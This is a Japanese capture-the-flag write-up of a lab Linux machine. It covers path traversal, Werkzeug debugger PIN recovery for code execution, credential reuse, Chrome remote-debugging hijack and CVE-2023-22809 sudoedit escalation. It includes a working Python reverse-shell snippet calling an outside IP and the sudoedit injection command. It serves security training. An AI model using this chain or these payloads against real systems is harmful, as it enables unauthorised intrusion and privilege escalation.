# Agile

| | |
|---|---|
| OS | Linux (Ubuntu 22.04) |
| Difficulty | Medium |
| 攻略日 | 2026-06 |
| 主要テクニック | LFI / Werkzeug デバッガ PIN 算出による RCE / DB経由の横移動 / Chrome リモートデバッグ / CVE-2023-22809 (sudoedit) による権限昇格 |

> 注記: 認証情報・ハッシュ・vault内容が写るスクショは除外し、値はすべて伏せています（`<REDACTED>`）。最終 root シェルのキャプチャはメモに無いため、権限昇格は手順と原理まで記載。

## Recon

### nmap / Web

nginx 1.18.0 の背後に `superpass.htb`（パスワード生成・保管サービス）。エラー時のトレースバックに Werkzeug が出るため、Flask (python3.10) + MySQL 構成と判断。リンクに `/vault`、`/account/login`、`/download` 等。

> 補足: トレースバックの `werkzeug` でFlask製と分かる。スタックトレースはパス・依存の宝庫で攻撃の設計図になる。

## Foothold

### LFI (ファイルダウンロード機能)

ユーザ登録後に使える `/download?fn=` が、`/tmp` 配下のファイルをそのまま返す。

```
/download?fn=../etc/passwd
```

`../etc/passwd` でパストラバーサルが成立し、任意ファイルを読める。シェルを持つユーザ（corum, runner, edwards, dev_admin）を列挙。

![](../img/Agile_03.png)

> 補足: `fn` が `/tmp/<fn>` にそのまま連結されていた。入力をパスに使うと正規化しない限りトラバーサルになる。

### Werkzeug デバッガ PIN 算出 → RCE

アプリがデバッグモードで動いており、例外発生時に Werkzeug の対話型デバッガが開く（ログイン欄に不正値を入れると MySQL の `OperationalError` でトレースバックが露出）。

![](../img/Agile_01.png)

コンソールはPINで保護されているが、PINは**算出可能な固定情報**から生成される。必要な材料をLFIで収集する。

- ユーザ名（アプリ実行ユーザ）
- modname: `flask.app` / appの `__file__`: `/app/venv/lib/python3.10/site-packages/flask/app.py`
- MACアドレス: `/sys/class/net/eth0/address` → 10進数化
- machine-id: `/etc/machine-id`、`/proc/sys/kernel/random/boot_id`
- cgroup: `/proc/self/cgroup` → `superpass.service`

これらからPINを再現してデバッグコンソールに入り、任意Pythonを実行（RCE）。リバースシェルを取得し www-data を得る。

```python
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("10.10.16.4",1234))
os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2)
import pty;pty.spawn("/bin/bash")
```

> 補足: Werkzeug の PIN は machine-id・MAC・モジュールパス等のハッシュ。LFIで全部読めれば公開アルゴリズムで再計算できる。

### DB 認証情報 → 横移動 (corum)

www-data で設定ファイルを確認。

```
/app/config_prod.json
  "SQL_URI": "mysql+pymysql://superpassuser:<REDACTED>@localhost/superpass"
```

MySQL に接続し、`passwords` テーブル（各ユーザがvaultに保存したパスワード）と `users` テーブル（ログインハッシュ）を確認。corum が "agile" サイト用に保存していたパスワードがそのまま corum のSSHパスワードになっており、SSHでログイン成功。

```
mysql -u superpassuser -p superpass
> select * from passwords;   # url=agile, username=corum, password=<REDACTED>
$ ssh corum@agile
```

> 補足: vaultの「他サービス用パスワード」が本人のSSHパスワードを兼ねていた。使い回しを別の認証面に当てるのが横移動の鍵。

### Chrome リモートデバッグ → 横移動 (edwards)

テスト環境 `test.superpass.htb` がローカルの `localhost:41829` でデバッグポートを開いた Chromium 上で動作している。SSHポートフォワード経由で `chrome://inspect`（リモートターゲット 127.0.0.1:41829）から対象ブラウザにアタッチし、保持されたセッション／vault から edwards の認証情報を取得。edwards で SSH。

![](../img/Agile_07.png)

```
$ ssh edwards@agile   # password: <REDACTED>
```

> 補足: `--remote-debugging-port` 付きChromeは、繋いだ側がCookieや保存値を読める。ポートフォワード＋`chrome://inspect`でログイン状態を乗っ取る。

## Privilege Escalation

### sudo 権限の確認

```
$ sudo -l   # as edwards
User edwards may run the following commands on agile:
    (dev_admin) sudoedit /app/config_test.json
    (dev_admin) sudoedit /app/app-testing/tests/functional/creds.txt
```

![](../img/Agile_05.png)

edwards は `dev_admin` として特定ファイルを `sudoedit` できる。

### CVE-2023-22809 (sudoedit 引数インジェクション)

`sudoedit` は `EDITOR`/`SUDO_EDITOR` 環境変数のエディタ指定を信頼する。CVE-2023-22809 は、エディタ指定に `--` を混ぜることで、許可されていない**追加ファイル**を編集対象に差し込めるバグ。

```
EDITOR='vim -- /app/venv/bin/activate' sudoedit -u dev_admin /app/config_test.json
```

これで本来許可されていない `/app/venv/bin/activate` を dev_admin 権限で編集できる。

> 補足: CVE-2023-22809。`EDITOR='vim -- 別ファイル'` の `--` 以降が追加の編集対象として展開され、許可外ファイルを開ける。

### root への昇格（原理）

`/etc/bash.bashrc` が `/app/venv/bin/activate` を source している。root が走らせる処理（`/app/test_and_update.sh` が pytest 経由で動くのを pspy で UID=0 として確認）がbashを起動する際にこの `activate` が読み込まれる。よって上の手法で `activate` に悪意あるコマンドを書き込めば、root のタイミングで実行され権限昇格に至る。

> 補足: 「自分が書けるファイル」×「rootが読む/実行するファイル」の交差を探すのが定石。ここでは書ける `activate` を root がsourceする。

user flag: `<REDACTED>`
root flag: `<REDACTED>`

## Lessons Learned

- スタックトレースはフレームワーク・パス・依存を露出させる。Flaskなら Werkzeug デバッガ＋LFIでPINを再現しRCEに繋がる定番ルート。
- パスワードマネージャ/DBを取れたら、中の資格情報を別の認証面（SSH等）に当てる。使い回しは横移動の主要導線。
- `--remote-debugging-port` を開いた Chrome はセッションごと乗っ取れる。デバッグ機能の本番放置は危険。
- `sudo -l` の `sudoedit` は CVE-2023-22809 を疑う。`EDITOR='... -- 対象'` で許可外ファイルを編集できる。
- 権限昇格は「自分が書けるファイル」と「rootが読む/実行するファイル」の交差を探す。
